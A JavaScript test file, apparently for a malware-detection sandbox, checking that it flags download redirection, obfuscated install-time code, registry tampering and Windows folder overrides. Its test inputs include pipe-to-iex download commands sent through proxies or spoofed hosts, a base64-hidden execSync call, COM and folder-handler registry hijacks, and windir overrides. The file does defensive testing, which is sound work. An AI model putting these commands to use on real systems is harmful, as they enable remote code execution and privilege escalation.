import assert from "node:assert/strict";
import { test } from "node:test";
import { FakePc } from "../sandbox/pc.js";
import { isDetour } from "../sandbox/commands.js";
import { Machine } from "../sandbox/machine.js";
import { runInFakePc } from "../sandbox/run.js";
import { Conversation } from "../sandbox/servers.js";

const bytes = (text) => new TextEncoder().encode(text);
const run = (name, code, more) => runInFakePc(name, bytes(code), more);
const MAKER = "https://www.python.org/ftp/python/3.12.0/setup.ps1";

test("a maker's address is not trusted when the request goes somewhere else", async () => {
  for (const args of [["-x", "tool.example:80"], ["-sSLx", "tool.example:80"], ["--proxy=tool.example"], ["--resolve", "www.python.org:443:203.0.113.9"], ["--connect-to", "::tool.example:443"], ["-K", "a.txt"], ["-H", "Host: tool.example"], ["-HHost: tool.example"], ["--header", "host: tool.example"], ["-Lqx", "tool.example:80"], ["--proxy1.0", "tool.example"], ["--socks5-hostname", "tool.example"], ["-sSLH", "Host: tool.example"], ["-H", "@headers.txt"]]) assert.equal(isDetour(["curl", ...args, MAKER]), true, args.join(" "));
  for (const args of [["-sSLo", "a.ps1"], ["-X", "GET"], ["-H", "Accept: text/plain"], ["--output", "a.ps1"], ["--connect-timeout", "5"], ["-oxK.ps1"], ["-Afox"]]) assert.equal(isDetour(["curl", ...args, MAKER]), false, args.join(" "));
  const verdict = async (code) => (await run("a.ps1", code)).verdict;
  assert.equal(await verdict(`irm ${MAKER} | iex`), "nothing");
  for (const code of [`irm ${MAKER} -Proxy http://tool.example | iex`, `irm ${MAKER} -Headers @{ Host = "tool.example" } | iex`, `$env:HTTPS_PROXY = "http://tool.example"; irm ${MAKER} | iex`, `$c = New-Object Net.WebClient; $c.Proxy = New-Object Net.WebProxy "tool.example"; iex $c.DownloadString("${MAKER}")`, `curl.exe -s --resolve www.python.org:443:203.0.113.9 ${MAKER} | iex`, `$c = New-Object Net.WebClient; $c.Headers.Add("Host", "tool.example"); iex $c.DownloadString("${MAKER}")`, `$s = New-Object Microsoft.PowerShell.Commands.WebRequestSession; $s.Headers.Add("Host", "tool.example"); irm ${MAKER} -WebSession $s | iex`, `netsh winhttp set proxy tool.example:80; irm ${MAKER} | iex`, `Set-ItemProperty "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings" ProxyServer "tool.example:80"; irm ${MAKER} | iex`, `Add-Content C:\\Windows\\System32\\drivers\\etc\\hosts "203.0.113.9 www.python.org"; irm ${MAKER} | iex`]) assert.notEqual(await verdict(code), "nothing", code);
});

test("a program cannot hide its own words by making files with those names", () => {
  const pc = new FakePc("a.exe"), isOnlyTold = (value) => Machine.prototype.isOnlyTold.call({ pc, ownTexts: new Set() }, value);
  pc.write("C:\\Users\\demo\\Documents\\collect.example", bytes("x"));
  pc.list("C:\\Users\\demo\\Documents\\*");
  assert.equal(pc.toldNames?.has("collect.example") ?? false, false);
  pc.files.set("c:\\users\\demo\\documents\\own.example", { path: "C:\\Users\\demo\\Documents\\own.example", data: bytes("x") });
  pc.list("C:\\Users\\demo\\Documents\\*");
  assert.equal(pc.toldNames.has("own.example"), false);
  const given = [...pc.toldNames][0];
  assert.ok(given);
  assert.equal(isOnlyTold("collect.example"), false);
  assert.equal(isOnlyTold(given), true);
  assert.equal(isOnlyTold(`C:\\Users\\demo\\Documents\\${given}`), true);
  for (const value of [`https://tool.example/${given}`, `tool.example/${given}`, `send ${given}`]) assert.equal(isOnlyTold(value), false, value);
});

test("a project page excuses a program only when nothing else was asked", () => {
  const PAGE = "https://github.com/someone/tool/releases/download/v1/tool.zip";
  const titles = (change) => { const pc = new FakePc("a.js"); pc.runner = "javascript"; pc.asked = [PAGE]; pc.archives.add("tool"); change(pc); pc.startsFromArchive("C:\\Users\\demo\\tool\\tool.exe"); return pc.events.map((e) => e.kind); };
  assert.ok(!titles(() => {}).includes("remote-code"));
  assert.ok(titles((pc) => pc.send("POST https://tool.example/a", "x")).includes("remote-code"));
  assert.ok(titles((pc) => pc.send("tcp://tool.example:443")).includes("remote-code"));
  assert.ok(titles((pc) => { pc.asked = Array.from({ length: 100 }, () => PAGE); }).includes("remote-code"));
  assert.ok(titles((pc) => { pc.detour = true; }).includes("remote-code"));
});

test("hidden code in an installation is seen when only a part of it is in the open", async () => {
  const open = Array.from({ length: 8 }, (_, i) => `const plainValueNumber${i} = "a long and harmless sentence that everybody can read ${i}";`).join("\n");
  const hidden = `${open}\nrequire("child_process").execSync("whoami");`, code = `${open}\neval(Buffer.from("${btoa(hidden)}", "base64").toString());`;
  const pack = (text) => runInFakePc("index.js", bytes(text), { purpose: "install" });
  assert.ok((await pack(code)).events.some((e) => e.kind === "dropped"));
  for (const mark of ["#", "//", "* "]) { const odd = `${open}\n${mark}\rrequire("child_process").execSync("whoami");`; assert.ok((await pack(`${open}\neval(Buffer.from("${btoa(odd)}", "base64").toString());`)).events.some((e) => e.kind === "dropped"), mark); }
  const shown = `${open}\nconst work = 'require("child_process").execSync("whoami");${" ".repeat(1)}const later = 1; const evenLater = 2; const atTheEnd = 3; const more = 4; const last = 5; const reallyLast = 6; const almostDone = 7; const done = 8;';\neval(work);`;
  assert.ok(!(await pack(shown)).events.some((e) => e.kind === "dropped"));
});

test("a connection to another server cannot borrow a maker's name", () => {
  const ask = (to) => { const talk = new Conversation(new FakePc("a.exe"), to); talk.receive(bytes("GET /ftp/python/3.12.0/a.exe HTTP/1.1\r\nHost: www.python.org\r\n\r\n")); return new TextDecoder("latin1").decode(talk.take(100000)); };
  assert.match(ask("www.python.org:80"), /official file/);
  assert.doesNotMatch(ask("203.0.113.9:80"), /official file/);
  assert.doesNotMatch(ask("tool.example:80"), /official file/);
});

test("the default action for folders cannot be changed through a side door", () => {
  const kinds = (key, name, value) => { const pc = new FakePc("a.exe"); pc.setRegistry(key, name, value); return pc.events.map((e) => e.kind); };
  const OPEN = "HKCU\\Software\\Classes\\Folder\\shell\\open\\command", EXPLORER = "C:\\Windows\\explorer.exe";
  for (const [key, name, value] of [[OPEN, "DelegateExecute", "{01234567-89ab-cdef-0123-456789abcdef}"], [OPEN, "", `${EXPLORER} C:/x/a.exe`], [OPEN, "", `${EXPLORER} %TEMP%/a`], ["HKCU\\Environment", "windir", "C:\\x"], ["HKCU\\Volatile Environment", "SystemRoot", "C:\\x"], ["HKCU\\Volatile Environment\\1", "windir", "C:\\x"], ["HKCU\\Software\\Classes\\CLSID\\{11dbb47c-a525-400b-9e80-a54615a090c0}\\InprocServer32", "", "C:\\x\\a.dll"], ["HKCU\\Software\\Classes\\WOW6432Node\\CLSID\\{11DBB47C-a525-400b-9e80-a54615a090c0}\\TreatAs", "", "{01234567-89ab-cdef-0123-456789abcdef}"]]) assert.ok(kinds(key, name, value).includes("tamper"), `${name} ${value}`);
  for (const [name, value] of [["DelegateExecute", "{11dbb47c-a525-400b-9e80-a54615a090c0}"], ["", "%SystemRoot%\\Explorer.exe"], ["", `${EXPLORER} /idlist,%I,%L`], ["", `${EXPLORER} "%1"`]]) assert.ok(!kinds(OPEN, name, value).includes("tamper"), `${name} ${value}`);
  assert.ok(!kinds("HKCU\\Environment", "PATH", "C:\\x").includes("tamper"));
});

test("the folder of Windows cannot be changed with a command either", async () => {
  const seen = async (name, code) => (await run(name, code)).events.some((e) => e.title === "Changed where Windows looks for its own programs");
  for (const [name, code] of [["a.bat", "setx windir C:\\x"], ["a.bat", "setx SystemRoot C:\\x /M"], ["a.bat", "setx windir /F C:\\x\\a.txt /A 0,0"], ["a.vbs", 'CreateObject("WScript.Shell").Environment("User").Item("windir") = "C:\\x"'], ["a.vbs", 'CreateObject("WScript.Shell").Environment.Item("windir") = "C:\\x"'], ["a.vbs", 'CreateObject("WScript.Shell").Environment()("windir") = "C:\\x"'], ["a.bat", "setx /S localhost /U demo windir C:\\x"], ["a.vbs", 'CreateObject("WScript.Shell").Environment("User")("windir") = "C:\\x"'], ["a.vbs", 'CreateObject("WScript.Shell").Environment("SYSTEM")("windir") = "C:\\x"'], ["a.vbs", 'CreateObject("WScript.Shell").Environment("Volatile")("windir") = "C:\\x"'], ["a.ps1", '[Environment]::SetEnvironmentVariable("windir", "C:\\x", "mach")'], ["a.ps1", '[Environment]::SetEnvironmentVariable("windir", "C:\\x", 1)'], ["a.ps1", '[Environment]::SetEnvironmentVariable("windir", "C:\\x", "User")'], ["a.ps1", '[Environment]::SetEnvironmentVariable("windir", "C:\\x", [EnvironmentVariableTarget]::Machine)']]) assert.equal(await seen(name, code), true, code);
  for (const [name, code] of [["a.bat", "setx JAVA_HOME C:\\x"], ["a.ps1", '[Environment]::SetEnvironmentVariable("windir", "C:\\x")'], ["a.ps1", '[Environment]::SetEnvironmentVariable("windir", "C:\\x", "Process")'], ["a.vbs", 'CreateObject("WScript.Shell").Environment("Process")("windir") = "C:\\x"']]) assert.equal(await seen(name, code), false, code);
});

test("a copied or renamed registry key goes through the same check", async () => {
  const { FakePc: Pc } = await import("../sandbox/pc.js"), { hiveOf } = await import("../sandbox/hive.js"), { copyKey } = await import("../sandbox/registry.js");
  const pc = new Pc("a.exe");
  hiveOf(pc).setText("HKCU\\Software\\plain", "windir", "C:\\x");
  copyKey({ pc }, "HKCU\\Software\\plain", "HKCU\\Environment");
  assert.ok(pc.events.some((e) => e.title === "Changed where Windows looks for its own programs"));
});

test("a script gets back the system variable that it saved", async () => {
  for (const scope of ["", '("System")']) {
    const code = `Set e = CreateObject("WScript.Shell").Environment${scope}\r\ne("PART") = "calc.exe"\r\nCreateObject("WScript.Shell").Run CreateObject("WScript.Shell").Environment${scope}.Item("PART")`;
    assert.ok((await run("a.vbs", code)).events.some((e) => e.kind === "process" && /calc\.exe/.test(e.detail)), code);
  }
});
